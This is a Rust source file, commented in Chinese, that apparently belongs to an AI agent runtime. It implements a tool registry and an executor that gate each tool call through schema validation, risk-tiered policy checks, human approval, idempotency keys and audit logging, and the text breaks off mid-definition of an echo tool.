//! Tool Registry + ToolExecutor（自研）。
//!
//! 铁律（`ARCHITECTURE.md` §3.2 / ADR-0006）：
//! - **ToolExecutor 必须自研**：策略前置 + 幂等键 + 审计，一个都不能少。
//! - 内建工具（read/write/edit/bash/grep/find/ls）由 `tools::builtin` 实现，
//!   但必须**穿过**本模块的管线才允许执行。
//! - 执行环境受控：路径必须落在 `work_dir` 内（`ExecutionEnv` 的接缝在 `loop/`）。
//!
//! 不允许的路径：
//! - Model Gateway 直接调工具（必须过 Policy）。
//! - 外部事件直接调工具（必须先 Policy Check）。

use std::collections::HashMap;
use std::sync::{Arc, OnceLock};

use async_trait::async_trait;
use serde_json::Value;
use tokio_util::sync::CancellationToken;

use crate::approval::Service as ApprovalService;
use crate::engine::{ToolOutcome, ToolRunner};
use crate::error::{Error, Result};
use crate::policy::{Action, Decision, Engine, Risk};
use crate::runtime::run::StepState;
use crate::runtime::task::{EventKind, Task};
use crate::store::Store;
use crate::util::now_ms;

pub mod builtin;
pub mod calendar;
pub mod chat_control;
pub mod craft;
pub mod health;
pub mod live_data;
pub mod location;
pub mod mail;
pub mod meme;
pub mod memory;
pub mod music;
pub mod notes;
pub mod photos;
pub mod project;
pub mod reminders;
pub mod skill;
pub mod soul;
pub mod spend;

/// 工具的元信息（注册表里存的东西）。
pub struct ToolSpec {
    pub name: String,
    pub description: String,
    pub schema: Value,
    /// 一次调用最多能造成的风险：作为策略判定的**下限**喂给
    /// `Engine::evaluate_with_floor`（策略可再上调，不可下调）。
    pub declared_risk: Risk,
    /// 是否声明可重试：决定**结果未知**（runner 返回 `Err`）后，同参调用能否
    /// 自动重放——`false` 时下一次同参调用升级为人工确认（G-3）。
    pub retryable: bool,
}

/// 执行请求。
#[derive(Debug, Clone, serde::Serialize, serde::Deserialize)]
pub struct ExecRequest {
    pub tool: String,
    pub params: Value,
    /// 资源标识（路径 / 接收方 / URL），用于策略判定。
    pub resource: String,
    /// 动作类别覆盖（默认用工具名）。
    pub action: Option<String>,
}

/// 执行结果。
#[derive(Debug, Clone)]
pub enum ExecOutcome {
    /// 已执行。
    Done {
        text: String,
        details: Value,
        from_cache: bool,
    },
    /// 停在审批闸门（任务应转 `waiting_approval`）。
    WaitingApproval { approval_id: String, risk: Risk },
    /// 策略直接拒绝（不是审批，是根本不允许）。
    Denied { reason: String },
}

/// 外挂工具来源（MCP）：只在真要工具时才拉起来。
type ExternSource = Box<dyn Fn() -> Vec<Arc<dyn ToolRunner>> + Send + Sync>;

/// 注册表：名字 → runner。
#[derive(Default)]
pub struct Registry {
    runners: HashMap<String, Arc<dyn ToolRunner>>,
    specs: HashMap<String, ToolSpec>,
    /// 外挂工具（MCP server）的来源。
    extern_source: Option<ExternSource>,
    /// 懒加载结果：`pally task list` 这类命令不该替用户起子进程。
    extern_tools: OnceLock<Vec<Arc<dyn ToolRunner>>>,
}

impl Registry {
    pub fn new() -> Self {
        Self::default()
    }

    /// 声明外挂工具来源；**首次访问工具时**才调用（可能 spawn 子进程）。
    pub fn set_extern_source(&mut self, source: ExternSource) {
        self.extern_source = Some(source);
    }

    fn extern_tools(&self) -> &[Arc<dyn ToolRunner>] {
        self.extern_tools.get_or_init(|| match &self.extern_source {
            Some(f) => f(),
            None => Vec::new(),
        })
    }

    /// 内置工具的声明风险按工具名推导。这是策略判定的**下限**（`Engine::
    /// evaluate_with_floor`：只能上调，不能下调），所以必须与 `policy::BASE_RULES`
    /// 的基础分级一致或更低——写高了等于绕过 BASE_RULES 单方面抬级。
    /// `bash` 的基础分级是 R2（`shell.exec`），敏感 / 不可逆命令由动态上调规则
    /// 抬到 R3，不在这里一刀切。
    pub fn register(&mut self, runner: Arc<dyn ToolRunner>, retryable: bool) {
        self.register_with_floor(runner, retryable, Risk::R0);
    }

    /// 带**额外**风险下限注册（插件工具用，ADR-0014）：与按工具名推导的下限取
    /// `max`——插件只能抬高自己工具的风险下限，不能把内建分级压下来。
    pub fn register_with_floor(
        &mut self,
        runner: Arc<dyn ToolRunner>,
        retryable: bool,
        floor: Risk,
    ) {
        let name = runner.name().to_string();
        let declared_risk = Self::declared_risk_for_name(&name).max(floor);
        self.specs.insert(
            name.clone(),
            ToolSpec {
                name: name.clone(),
                description: runner.description().to_string(),
                schema: runner.schema(),
                declared_risk,
                retryable,
            },
        );
        self.runners.insert(name, runner);
    }

    /// 只登记 spec、不挂 runner（插件宿主路径用）：runner 由 per-task 适配器
    /// 提供（`engine::plugin_runners_for`），但风险下限与工具列表口径必须与
    /// 全局注册一致。
    pub fn register_spec_only(
        &mut self,
        name: &str,
        description: &str,
        schema: Value,
        retryable: bool,
    ) {
        let declared_risk = Self::declared_risk_for_name(name);
        self.specs.insert(
            name.to_string(),
            ToolSpec {
                name: name.to_string(),
                description: description.to_string(),
                schema,
                declared_risk,
                retryable,
            },
        );
    }
    /// 按工具名推导的声明风险下限。这是策略判定的**下限**（`Engine::
    /// evaluate_with_floor`：只能上调，不能下调），必须与 `policy::BASE_RULES`
    /// 的基础分级一致或更低——写高了等于绕过 BASE_RULES 单方面抬级。
    pub fn declared_risk_for_name(name: &str) -> Risk {
        match name {
            "read" | "ls" | "grep" | "find" | "mail_list" | "mail_read" | "echo"
            | "meme_lookup" | "skill_read" => Risk::R0, // 本机只读梗库与技能说明读取
            // 可逆本地写也沿用逐次确认语义（R2，
            // 与 BASE_RULES fs.write / fs.edit 同级）；allow_all 下自动。
            "write" | "edit" => Risk::R2,
            "mood_check" | "heart_rate_check" | "sleep_check" => Risk::R1, // 本库健康样本只读：与 connector.read 同级
            // 当前定位（ADR-0043）：坐标由宿主原生取、经原生专用端点回传，
            // 本机只读事实——与 connector.read 同级（对外披露面见 PERMISSIONS.md）。
            "location_current" | "weather_get" | "stock_quote" | "fx_rate" => Risk::R1,
            "spend_log" | "spend_summary" => Risk::R1, // 本库账本读写：R1，与 BASE_RULES spend.* 同级
            "memory_save" | "memory_search" | "memory_delete" => Risk::R1, // 本库长期记忆读写：与 BASE_RULES memory.* 同级
            "project_note" => Risk::R1, // 本库项目共享上下文写：与 BASE_RULES project.write 同级
            // Chat Agent 的后台控制（ADR-0033）：对本机任务的控制面操作，R1 自动放行留审计。
            "agent_steer" | "agent_cancel" => Risk::R1,
            "health_import" => Risk::R1, // 本库健康样本写：与 BASE_RULES `health.write` 同级
            // Apple 本机连接器读（照片 / 音乐 / 备忘录 / 提醒 / 日历）：映射
            // `connector.read`（R1 自动放行留审计）。只读元数据，不取图像 /
            // 音频内容。
            "photos_recent" | "music_now_playing" | "notes_list" | "reminders_list"
            | "calendar_today" => Risk::R1,
            // Apple 本机连接器写（新建提醒 / 日程）：R2，与 BASE_RULES
            // `connector.write` / `calendar.write` 同级；不可自动重试（G-3）。
            "reminder_add" | "calendar_add" => Risk::R2,
            "mail_send" => Risk::R2, // 对外通信：与 BASE_RULES `mail.send` 同级
            "bash" => Risk::R2,      // 任意命令：与 BASE_RULES `shell.exec` 同级
            // 产品插件工具：外部网络与子 agent R2。
            "webfetch" | "delegate_task" => Risk::R2,
            _ => Risk::R1,
        }
    }

    /// 工具声明的风险下限（喂给 `Engine::evaluate_with_floor`）。
    /// 未登记元信息的工具（MCP 外挂）不设下限——其分级由 `mcp.call` 规则决定。
    pub fn declared_risk(&self, name: &str) -> Risk {
        self.specs
            .get(name)
            .map(|s| s.declared_risk)
            .unwrap_or(Risk::R0)
    }

    pub fn names(&self) -> Vec<String> {
        let mut v: Vec<_> = self
            .specs
            .keys()
            .cloned()
            .chain(self.extern_tools().iter().map(|r| r.name().to_string()))
            .collect();
        v.sort();
        v.dedup();
        v
    }

    pub fn specs(&self) -> Vec<&ToolSpec> {
        self.specs.values().collect()
    }

    /// 工具是否声明「可重试」（结果未知时能否自动重放，G-3）。
    ///
    /// 未登记元信息的工具（MCP 外挂）一律按**不可重试**处理——宿主不知道
    /// 它的副作用语义，宁可多问一次人。
    pub fn is_retryable(&self, name: &str) -> bool {
        self.specs.get(name).map(|s| s.retryable).unwrap_or(false)
    }

    pub fn get(&self, name: &str) -> Option<&Arc<dyn ToolRunner>> {
        self.runners
            .get(name)
            .or_else(|| self.extern_tools().iter().find(|r| r.name() == name))
    }

    pub fn all(&self) -> Vec<Arc<dyn ToolRunner>> {
        self.runners
            .values()
            .cloned()
            .chain(self.extern_tools().iter().cloned())
            .collect()
    }
}

/// ToolExecutor：策略 → 幂等 → 执行 → 审计。**唯一**允许调用工具的地方。
pub struct Executor {
    pub registry: Arc<Registry>,
    pub policy: Engine,
    pub approvals: ApprovalService,
    pub store: Store,
    /// 运行中任务的取消令牌表（与 Runtime 共享；工具执行可被任务取消中止）。
    pub signals: Arc<crate::runtime::SignalMap>,
    /// `log_body`：显式开启才把工具输出全文落 debug 日志（默认关）。
    pub log_body: bool,
}

impl Executor {
    #[allow(clippy::too_many_arguments)]
    pub fn new(
        registry: Arc<Registry>,
        policy: Engine,
        approvals: ApprovalService,
        store: Store,
        signals: Arc<crate::runtime::SignalMap>,
        log_body: bool,
    ) -> Self {
        Self {
            registry,
            policy,
            approvals,
            store,
            signals,
            log_body,
        }
    }

    fn action_of(&self, req: &ExecRequest) -> Action {
        let resource = if req.resource.is_empty() {
            extract_resource(&req.tool, &req.params)
        } else {
            req.resource.clone()
        };
        Action::new(
            req.action.clone().unwrap_or_else(|| tool_action(&req.tool)),
            resource,
            req.params.clone(),
        )
    }

    /// 纯预览（`/v1/policy/evaluate`）：按 `Action` 求值，先做与执行入口同一个
    /// 「申报资源 vs 参数资源」校验，避免预览说可放行、执行却被拒。
    pub fn evaluate_action(&self, action: &Action) -> Decision {
        let tool = tool_for_action(&self.registry, &action.action);
        let actual = match &tool {
            Some(t) => extract_resource(t, &action.parameters),
            None => extract_resource(&action.action, &action.parameters),
        };
        if let Some(reason) = conflict_from(&actual, &action.resource) {
            return Decision {
                risk: Risk::R3,
                allowed: false,
                needs_approval: false,
                requires_second_factor: false,
                reason,
                grant: None,
                policy_version: self.policy.policy_version,
            };
        }
        // 风险下限与执行侧同源：反查到哪个工具就用它声明的下限（找不到
        // 对应工具时无下限，与未登记工具的执行口径一致）。
        let floor = match &tool {
            Some(t) => self.registry.declared_risk(t),
            None => Risk::R0,
        };
        self.policy.evaluate_with_floor(action, floor, now_ms())
    }

    /// 先求值策略（不执行），供 UI 预览「这个动作属于哪一级」。
    /// 与 `execute` 同一口径：带工具声明的风险下限。
    pub fn evaluate(&self, req: &ExecRequest) -> Decision {
        if let Some(reason) = declared_resource_conflict(&req.tool, &req.params, &req.resource) {
            // 预览也不能按申报值「放行」：执行时会被拒。
            return Decision {
                risk: Risk::R3,
                allowed: false,
                needs_approval: false,
                requires_second_factor: false,
                reason,
                grant: None,
                policy_version: self.policy.policy_version,
            };
        }
        self.policy.evaluate_with_floor(
            &self.action_of(req),
            self.registry.declared_risk(&req.tool),
            now_ms(),
        )
    }

    /// 执行一次工具调用。
    ///
    /// 顺序固定：**参数校验 → 策略 → 审批闸门 → 幂等查重 → 执行 → 幂等记账 → 审计**。
    /// runner 从全局注册表按工具名取；任务级工具（`soul_note` / `project_note`）
    /// 不在注册表里，由持有它的调用方走 [`Self::execute_with`]（见 `GuardedRunner`）。
    pub async fn execute(&self, task: &Task, req: ExecRequest) -> Result<ExecOutcome> {
        let runner = self
            .registry
            .get(&req.tool)
            .ok_or_else(|| Error::tool(&req.tool, "工具未注册"))?
            .clone();
        self.execute_with(task, req, runner).await
    }

    /// 同 [`Self::execute`]，但 runner 由调用方给定——**任务级工具的唯一入口**。
    ///
    /// 管线一字不改：稳定的是「校验 → 策略 → 审批 → 幂等 → 审计」，变的只是
    /// 从哪儿拿到 runner。名不对即报错（防止把 A 工具的策略判定记到 B 头上）。
    pub async fn execute_with(
        &self,
        task: &Task,
        req: ExecRequest,
        runner: Arc<dyn ToolRunner>,
    ) -> Result<ExecOutcome> {
        let logical_step_id = uuid::Uuid::now_v7().to_string();
        self.execute_with_logical_id(task, req, runner, &logical_step_id)
            .await
    }

    /// Executes a provider tool-call as a stable logical operation within its Run.
    pub async fn execute_with_logical_id(
        &self,
        task: &Task,
        req: ExecRequest,
        runner: Arc<dyn ToolRunner>,
        logical_step_id: &str,
    ) -> Result<ExecOutcome> {
        if runner.name() != req.tool {
            return Err(Error::tool(
                &req.tool,
                format!("runner 名不符（{}）", runner.name()),
            ));
        }
        validate_params(&req.tool, &runner.schema(), &req.params)?;
        if let Some(reason) = declared_resource_conflict(&req.tool, &req.params, &req.resource) {
            // 申报与参数脱钩 ⇒ 边界与审批卡都不可信：不执行、也不进审批
            // （审批卡会按申报值展示，等于让人批错东西），但仍落一条拒绝判定。
            self.store.append_event(
                &task.id,
                EventKind::PolicyEvaluated {
                    risk: Risk::R3.as_str().to_string(),
                    allowed: false,
                    reason: reason.clone(),
                    policy_version: self.policy.policy_version,
                    grant_id: None,
                },
            )?;
            return Ok(ExecOutcome::Denied { reason });
        }
        let action = self.action_of(&req);
        // 工具声明的风险是下限：策略只能上调，不能下调（ToolSpec::declared_risk）。
        let decision = self.policy.evaluate_with_floor_in(
            &action,
            self.registry.declared_risk(&req.tool),
            now_ms(),
            task.work_dir.as_deref().map(std::path::Path::new),
        );
        let policy_event = EventKind::PolicyEvaluated {
            risk: decision.risk.as_str().to_string(),
            allowed: decision.allowed,
            reason: decision.reason.clone(),
            // 写进审计，回放时能对上「当时是哪一版策略」与「哪条授权放行」。
            policy_version: decision.policy_version,
            grant_id: decision.grant.as_ref().map(|g| g.id()),
        };

        if !decision.allowed {
            // 未放行：判定事件单独落库（审批 / 拒绝路径在此返回）。
            self.store.append_event(&task.id, policy_event)?;
            if decision.needs_approval {
                let ap = self
                    .approvals
                    .request(&task.id, &action, decision.risk, now_ms())?;
                // 落「待执行」，这样跨进程批准后仍能真正执行（否则闸门只是装饰）。
                self.store.save_pending_exec(
                    &ap.id,
                    &task.id,
                    &req.tool,
                    &action.resource,
                    &req.params,
                )?;
                let run = self.store.begin_run(&task.id)?;
                if run.state != crate::runtime::run::RunState::Running {
                    return Err(Error::store("Run 正在等待用户处理，不能创建新的待执行操作"));
                }
                self.store.set_run_waiting_user(&run.id, &req.tool)?;
                return Ok(ExecOutcome::WaitingApproval {
                    approval_id: ap.id,
                    risk: decision.risk,
                });
            }
            return Ok(ExecOutcome::Denied {
                reason: decision.reason,
            });
        }

        self.execute_admitted_with_logical_id(
            task,
            req,
            runner,
            logical_step_id,
            vec![policy_event],
        )
        .await
    }

    /// **已准入**的执行：策略与审批已在 octet 准入钩子（`engine::PolicyHook`）
    /// 完成，这里只做 run/step 记账 + 幂等 + 审计 + 派发（`run_audited` 骨架）。
    ///
    /// loop 路径（`ToolBridge`）与直调路径（`execute_with_logical_id` 的放行
    /// 分支）共用这一段——记账口径只有一份。`pre_events`：直调路径把本入口
    /// 的策略判定与 ToolStarted 同事务落库；loop 路径传空（hook 已落）。
    pub async fn execute_admitted_with_logical_id(
        &self,
        task: &Task,
        req: ExecRequest,
        runner: Arc<dyn ToolRunner>,
        logical_step_id: &str,
        pre_events: Vec<EventKind>,
    ) -> Result<ExecOutcome> {
        if runner.name() != req.tool {
            return Err(Error::tool(
                &req.tool,
                format!("runner 名不符（{}）", runner.name()),
            ));
        }
        if let Some(reason) = declared_resource_conflict(&req.tool, &req.params, &req.resource) {
            return Ok(ExecOutcome::Denied { reason });
        }
        let action = self.action_of(&req);
        let params_hash = action.parameters_hash();
        let run = self.store.begin_run(&task.id)?;
        if run.state != crate::runtime::run::RunState::Running {
            return Err(Error::store(
                "Run 正在等待用户处理；结果不明的写操作不会自动重发",
            ));
        }
        let action_type = action_type_for(&req.tool);
        let step = self.store.prepare_run_step(
            &run.id,
            logical_step_id,
            &req.tool,
            action_type,
            &params_hash,
        )?;
        self.run_audited(
            &task.id,
            &run.id,
            &step.id,
            &req,
            &step.idempotency_key,
            &params_hash,
            action_type,
            runner,
            pre_events,
        )
        .await
    }

    /// 审批被批准后继续执行（跳过策略闸门，但仍走幂等 + 审计）。
    ///
    /// 人工批准本身就是「确认」：这里**不**再套 G-3 的未知结果守卫。
    pub async fn execute_approved(
        &self,
        task: &Task,
        req: ExecRequest,
        approval_id: &str,
    ) -> Result<ExecOutcome> {
        let runner = self
            .registry
            .get(&req.tool)
            .ok_or_else(|| Error::tool(&req.tool, "工具未注册"))?
            .clone();
        self.execute_approved_with(task, req, approval_id, runner)
            .await
    }

    /// 同 [`Self::execute_approved`]，runner 由调用方给定（任务级工具获批后
    /// 不能因为「不在注册表」而卡死——待执行请求里有工具名，但 runner 得靠
    /// 该任务的工具集重建）。
    pub async fn execute_approved_with(
        &self,
        task: &Task,
        req: ExecRequest,
        approval_id: &str,
        runner: Arc<dyn ToolRunner>,
    ) -> Result<ExecOutcome> {
        if runner.name() != req.tool {
            return Err(Error::tool(
                &req.tool,
                format!("runner 名不符（{}）", runner.name()),
            ));
        }
        if let Some(reason) = declared_resource_conflict(&req.tool, &req.params, &req.resource) {
            // 审批是按申报资源签发的；参数指向别处就说明批错了对象。
            return Err(Error::approval(reason));
        }
        let action = self.action_of(&req);
        // 校验：审批必须存在、已批准、且参数哈希一致（NFR-SEC-2）。
        let ap = self
            .approvals
            .get(approval_id)?
            .ok_or_else(|| Error::approval("审批请求不存在"))?;
        if ap.status != crate::approval::ApprovalStatus::Approved {
            return Err(Error::approval(format!(
                "审批 {} 未批准（当前 {}）",
                approval_id,
                ap.status.as_str()
            )));
        }
        if ap.params_hash != action.parameters_hash() {
            return Err(Error::approval("参数已变化：审批失效，必须重新请求"));
        }
        // G-2：执行侧复核有效期——「先批准、后延迟执行」跨过 `expires_at`
        // 就不再执行（过期即失效，不只在决定那一刻生效）。审批行同步置
        // `expired`，审计留一条 Note 说明未执行的原因。
        let now = now_ms();
        if ap.is_expired(now) {
            let mut expired = ap.clone();
            expired.status = crate::approval::ApprovalStatus::Expired;
            expired.decided_at = Some(now);
            expired.reason = Some("批准后未在有效期内执行".into());
            self.store.decide_approval(&expired)?;
            self.store.append_event(
                &task.id,
                EventKind::Note {
                    text: format!(
                        "审批 {} 已过期（批准后未在有效期内执行），未执行 {}",
                        approval_id, req.tool
                    ),
                },
            )?;
            return Err(Error::approval(format!(
                "审批 {approval_id} 已过期：批准后未在有效期内执行，必须重新请求"
            )));
        }

        // 批准的参数在 `execute` 入口已校验过（哈希绑定保证是同一份），这里再过
        // 一遍是纵深防御：`execute_approved` 也是对外入口，不依赖调用方守纪律。
        validate_params(&req.tool, &runner.schema(), &req.params)?;
        let mut run = self.store.begin_run(&task.id)?;
        if run.state == crate::runtime::run::RunState::WaitingUser {
            if self.store.has_uncertain_steps(&run.id)? {
                return Err(Error::store("Run 有结果不明的步骤，审批不能代替对账"));
            }
            self.store
                .set_run_state(&run.id, crate::runtime::run::RunState::Running, None)?;
            run.state = crate::runtime::run::RunState::Running;
        }
        if run.state != crate::runtime::run::RunState::Running {
            return Err(Error::store("Run 未处于可执行状态"));
        }
        let params_hash = action.parameters_hash();
        let action_type = action_type_for(&req.tool);
        let step = self.store.prepare_run_step(
            &run.id,
            approval_id,
            &req.tool,
            action_type,
            &params_hash,
        )?;
        self.run_audited(
            &task.id,
            &run.id,
            &step.id,
            &req,
            &step.idempotency_key,
            &params_hash,
            action_type,
            runner,
            Vec::new(),
        )
        .await
    }

    /// `execute` 与 `execute_approved` 的共享骨架：幂等查重 → 事件批量落库 →
    /// 执行 → 幂等记账 → ToolFinished → 结果映射。
    ///
    /// `pre_events`（如策略判定）与 ToolStarted 同事务写入。
    /// 错误结果一律返回 `Err`（与 `execute` 语义一致；过去 `execute_approved`
    /// 把错误结果当成功返回、任务被误标 Succeeded，这里统一修正）。
    #[allow(clippy::too_many_arguments)]
    async fn run_audited(
        &self,
        task_id: &str,
        run_id: &str,
        step_id: &str,
        req: &ExecRequest,
        key: &str,
        params_hash: &str,
        action_type: crate::runtime::run::ActionType,
        runner: Arc<dyn ToolRunner>,
        pre_events: Vec<EventKind>,
    ) -> Result<ExecOutcome> {
        let cached = self.store.idempotent_lookup(key)?;
        let step = self.store.get_run_step(step_id)?;
        if let Some(step) = step.as_ref() {
            // 已确认完成的步骤绝不再派发：有幂等结果就复用，只有人工
            // `confirmed_applied` 留痕时回一条固定说明，不伪造工具输出。
            if step.state == StepState::Completed {
                if !pre_events.is_empty() {
                    self.store.append_events(task_id, pre_events)?;
                }
                let text = cached.unwrap_or_else(|| {
                    "该步骤已确认完成，未重放副作用；如需结果请人工核对".to_string()
                });
                self.store.append_event(
                    task_id,
                    EventKind::ToolFinished {
                        tool: req.tool.clone(),
                        ok: true,
                        idempotency_key: key.to_string(),
                    },
                )?;
                return Ok(ExecOutcome::Done {
                    text,
                    details: Value::Null,
                    from_cache: true,
                });
            }
            if matches!(step.state, StepState::Dispatched | StepState::Uncertain)
                && cached.is_none()
            {
                return Err(Error::store("步骤已派发或结果待对账，不能重放"));
            }
        }
        if let Some(cached) = cached {
            tracing::info!(target: "pally::tools", tool = %req.tool, "幂等命中，跳过重复副作用");
            // A cached success is explicit completion evidence after a crash.
            self.store.complete_run_step(step_id)?;
            if !pre_events.is_empty() {
                self.store.append_events(task_id, pre_events)?;
            }
            self.store.append_event(
                task_id,
                EventKind::ToolFinished {
                    tool: req.tool.clone(),
                    ok: true,
                    idempotency_key: key.to_string(),
                },
            )?;
            return Ok(ExecOutcome::Done {
                text: cached,
                details: Value::Null,
                from_cache: true,
            });
        }

        let mut batch = pre_events;
        batch.push(EventKind::ToolStarted {
            tool: req.tool.clone(),
            idempotency_key: key.to_string(),
            params_hash: params_hash.to_string(),
        });
        self.store.append_events(task_id, batch)?;
        self.store.mark_step_dispatched(step_id)?;

        // 取消信号：运行中的任务取消时同步中止在跑的工具。
        let signal = self
            .signals
            .lock()
            .ok()
            .and_then(|m| m.get(task_id).cloned())
            .unwrap_or_default();

        let observer: Arc<dyn Fn(String) + Send + Sync> = Arc::new(|_line: String| {});
        tracing::debug!(target: "pally::tools", run_id, step_id, "dispatching durable run step");
        let outcome = match runner.run(key, req.params.clone(), signal, observer).await {
            Ok(o) => o,
            Err(e) => {
                // Do not persist the raw error in a user-facing event. A dispatched
                // non-idempotent write is uncertain, never an implicit retry prompt.
                self.store.append_event(
                    task_id,
                    EventKind::ToolFinished {
                        tool: req.tool.clone(),
                        ok: false,
                        idempotency_key: key.to_string(),
                    },
                )?;
                if action_type.may_auto_retry() {
                    self.store.fail_run_step(step_id)?;
                } else {
                    self.store.mark_step_uncertain(step_id)?;
                }
                return Err(e);
            }
        };

        // 正文默认不进日志；`log_body` 显式开启才落 debug（NFR-PRIV-1）。
        if self.log_body {
            tracing::debug!(target: "pally::tools", tool = %req.tool, text = %outcome.text, "工具输出全文（log_body 开启）");
        }

        if outcome.is_error {
            self.store.append_event(
                task_id,
                EventKind::ToolFinished {
                    tool: req.tool.clone(),
                    ok: false,
                    idempotency_key: key.to_string(),
                },
            )?;
            if action_type.may_auto_retry() {
                self.store.fail_run_step(step_id)?;
            } else {
                self.store.mark_step_uncertain(step_id)?;
            }
            return Err(Error::tool(&req.tool, &outcome.text));
        }

        self.store
            .idempotent_record(key, &req.tool, &outcome.text)?;
        self.store.complete_run_step(step_id)?;
        self.store.append_event(
            task_id,
            EventKind::ToolFinished {
                tool: req.tool.clone(),
                ok: true,
                idempotency_key: key.to_string(),
            },
        )?;
        Ok(ExecOutcome::Done {
            text: outcome.text,
            details: outcome.details,
            from_cache: false,
        })
    }
}

/// 参数形状校验（G4）：参数不合工具 schema 就不交给 runner。
///
/// Agent Loop 路径由运行时在调用前按工具 schema 校验，但 `pally tool`
/// 直调与 `execute_approved` 不经过它——这两条都是对外入口，Executor 自己补一道。
/// 只校验形状，不改写参数（哈希绑定不受影响）。
///
/// schema 本身编译不过（工具给的不是合法 JSON Schema）按「无法校验」放行并告警：
/// MCP 外挂的 schema 质量不受本仓库控制，不能因为它写坏了就把整个工具关死。
pub fn validate_params(tool: &str, schema: &Value, params: &Value) -> Result<()> {
    let compiled = match jsonschema::JSONSchema::compile(schema) {
        Ok(c) => c,
        Err(e) => {
            tracing::warn!(
                target: "pally::tools",
                tool,
                error = %e,
                "工具 schema 无法编译，跳过参数校验"
            );
            return Ok(());
        }
    };
    let Err(errors) = compiled.validate(params) else {
        return Ok(());
    };
    // 只带前 5 条：错误信息进终端与审计，不该被几十条枚举淹没。
    let reasons: Vec<String> = errors
        .take(5)
        .map(|e| {
            let path = e.instance_path.to_string();
            if path.is_empty() {
                e.to_string()
            } else {
                format!("{path}：{e}")
            }
        })
        .collect();
    Err(Error::tool(
        tool,
        format!("参数不符合工具 schema：{}", reasons.join("；")),
    ))
}

/// 「结果未知」标记键（G-3）。
///
/// 存在 `idempotency` 表里，但**不含 `step_seq`**：幂等键按步骤区分（G-5），
/// 而这里要识别的是「同一任务里同一工具同一参数**跨步骤**的重放」。
/// 前缀 `unknown:` 与真实幂等键（`{task_id}:{step}:{hash}`，task_id 是 UUID）
/// 不可能冲突；随 `prune_idempotency_before` 一起按保留期清理。
pub fn unknown_key(task_id: &str, tool: &str, params_hash: &str) -> String {
    format!("unknown:{task_id}:{tool}:{params_hash}")
}

fn action_type_for(tool: &str) -> crate::runtime::run::ActionType {
    use crate::runtime::run::ActionType;
    match tool {
        "read" | "ls" | "grep" | "find" | "echo" | "mail_list" | "mail_read" | "mood_check"
        | "heart_rate_check" | "sleep_check" | "spend_summary" | "memory_search"
        | "photos_recent" | "music_now_playing" | "notes_list" | "reminders_list"
        | "calendar_today" | "location_current" | "weather_get" | "stock_quote" | "fx_rate"
        | "webfetch" | "meme_lookup" | "skill_read" => {
            ActionType::ReadOnly
        }
        // memory_save installs a guarded local compensation before returning success.
        "memory_save" => ActionType::ReversibleWrite,
        "mail_send" | "calendar_add" | "reminder_add" => ActionType::ExternalWrite,
        // Unknown/MCP tools and other mutations are never assumed idempotent.
        _ => ActionType::Irreversible,
    }
}

/// 工具名 → 策略动作名（与 `policy::BASE_RULES` 的前缀对齐）。
pub fn tool_action(tool: &str) -> String {
    match tool {
        "read" => "fs.read",
        "ls" => "fs.list",
        "grep" => "fs.grep",
        "find" => "fs.find",
        "write" => "fs.write",
        "edit" => "fs.edit",
        "bash" => "shell.exec",
        // Apple 本机连接器读（邮件 / 照片 / 音乐 / 备忘录 / 提醒 / 日历）：与
        // mail/calendar/reminders 同族，统一按「连接器读」判级（R1，在自动
        // 放行白名单内）。此前 mail_list / mail_read 漏映射，落 `other` 用裸
        // 工具名判级，BASE_RULES 不认识 → 兜底 R1 且不在白名单 → 每次读信都
        // 弹审批（2026-11-12 Nova 批准风暴实证）。
        "mail_list" | "mail_read" | "photos_recent" | "music_now_playing" | "notes_list"
        | "reminders_list" | "calendar_today" | "weather_get" | "stock_quote" | "fx_rate" => {
            "connector.read"
        }
        // 邮件发信：对外通信，R2 逐次确认（BASE_RULES `mail.send` 槽位）。
        "mail_send" => "mail.send",
        "mood_check" | "heart_rate_check" | "sleep_check" => "connector.read",
        // 当前定位（ADR-0043）：`location.read` → R1（在自动放行白名单内，
        // 同 `connector.read` 口径）。
        "location_current" => "location.read",
        // Apple 本机连接器写（新建提醒 / 日程）：R2 逐次确认。BASE_RULES 的
        // `connector.write` / `calendar.write` 槽位首次有工具使用。
        "reminder_add" => "connector.write",
        "calendar_add" => "calendar.write",
        "spend_log" => "spend.log",
        "spend_summary" => "spend.read",
        // 长期记忆（P1.23）：本库读写，R1 自动放行留审计。
        "memory_save" | "memory_delete" => "memory.write",
        "memory_search" => "memory.read",
        "meme_lookup" => "meme.read", // 本机只读梗库：与 fs.read 同级，自动放行留审计
        "skill_read" => "skill.read", // 按需读取可用技能正文：与 fs.read 同级，自动放行留审计
        // Soul 自我追加（P1.26）：本库人格底稿，R1 自动放行留审计。
        "soul_note" => "soul.write",
        // 项目共享上下文（P1.29）：本库项目文档，R1 自动放行留审计。
        "project_note" => "project.write",
        // Chat Agent 的后台任务控制（双 Agent，ADR-0033/0045）：steer 注入 /
        // 取消，全本机控制面。必须有映射：漏了会落 `other` 裸名兜底 R1 且不在
        // 自动放行白名单，每次控制都停审批（2026-11-12 mail_list 漏映射风暴同款）。
        "agent_steer" => "task.steer",
        "agent_cancel" => "task.cancel",
        // Craft（ADR-0037）：编译工作区里的 craft 应用，只写 work_dir 内的产物，R1。
        "craft_build" => "craft.build",
        "health_import" => "health.write",
        // octet 原生协作工具（ADR-0047）：派发 / 追投 / 传信 / 中断是「委派」
        // （子代理可继续执行任意工具，R2 逐次确认）；等待与查看是本机观察面
        // （R1 自动放行留审计）。
        "spawn_agent" | "followup_task" | "send_message" | "interrupt_agent" => "agent.delegate",
        "wait_agent" | "list_agents" => "agent.state",
        // Pally Kit（ADR-0047）：todo / goal / plan_mode / ask_user 都是本地
        // 会话状态类（R1，自动放行留审计）。
        "todo" | "goal" | "plan_mode_start" | "plan_mode_complete" | "ask_user" => "agent.state",
        // 外部 MCP 工具统一按一类判风险（宿主不知道它到底能干什么）。
        other if other.starts_with("mcp__") => "mcp.call",
        other => other,
    }
    .to_string()
}

/// 路径必须在 `work_dir` 内（防穿越）。
pub fn ensure_inside(root: &std::path::Path, target: &std::path::Path) -> Result<()> {
    let root = root.canonicalize().unwrap_or_else(|_| root.to_path_buf());
    let target = target
        .canonicalize()
        .unwrap_or_else(|_| target.to_path_buf());
    if target.starts_with(&root) {
        Ok(())
    } else {
        Err(Error::PolicyDenied {
            reason: format!(
                "路径越界：{} 不在允许的工作目录 {} 内",
                target.display(),
                root.display()
            ),
        })
    }
}

/// 一个「回声」工具：离线 / 冒烟用，不做任何副作用。
pub struct EchoTool;

#[async_trait]
impl ToolRunner for EchoTool {
    fn name(&self) -> &str {
        "echo"
    }
    fn description(&self) -> &str {
